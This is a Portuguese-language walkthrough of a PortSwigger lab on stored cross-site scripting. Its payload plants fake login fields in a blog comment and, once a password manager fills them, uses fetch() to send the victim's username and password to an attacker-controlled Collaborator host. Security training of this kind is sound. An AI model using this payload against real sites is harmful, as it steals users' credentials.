# Lab 15 — Exploiting cross-site scripting to capture passwords

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords  
**Categoria:** XSS

## Objetivo
Capturar usuário e senha da vítima (auto-preenchidos pelo gerenciador de senhas) e usá-los para logar na aplicação.

## Vulnerabilidade
Stored XSS nos comentários do blog. A vítima usa um gerenciador de senhas que preenche automaticamente credenciais em campos de login. Ao injetar campos de usuário e senha falsos via XSS, é possível capturar as credenciais quando o gerenciador as preenche automaticamente.

## Passos para resolver
1. Obtenha seu subdomínio Burp Collaborator (aba Collaborator → Copy to clipboard)
2. Acesse um post do blog
3. Submeta um comentário com o payload abaixo (substitua `SEU-COLLABORATOR`)
4. Aguarde o bot visualizar a página — o gerenciador de senhas do bot preenche os campos falsos
5. Quando a senha é preenchida, o evento `onchange` dispara e envia as credenciais
6. Verifique no Collaborator as credenciais capturadas (formato: `usuario:senha`)
7. Use as credenciais para logar na aplicação

## Payload
```html
<input name=username id=username>
<input type=password name=password onchange="
  if(this.value.length>1)
    fetch('https://SEU-COLLABORATOR.burpcollaborator.net', {
      method:'POST',
      mode:'no-cors',
      body: username.value+':'+this.value
    })
">
```

## Por que funciona
Gerenciadores de senhas procuram campos com `name="username"` (ou similar) e `type="password"` em qualquer página. Quando os encontram, preenchem automaticamente — sem verificar se são campos legítimos ou injetados por XSS. O evento `onchange` é disparado quando o valor do campo de senha muda (pelo preenchimento automático). O handler então exfiltra `username.value + ':' + this.value` (as credenciais completas) para o servidor do atacante. Funciona mesmo com cookies `HttpOnly`, pois captura a senha em texto claro.
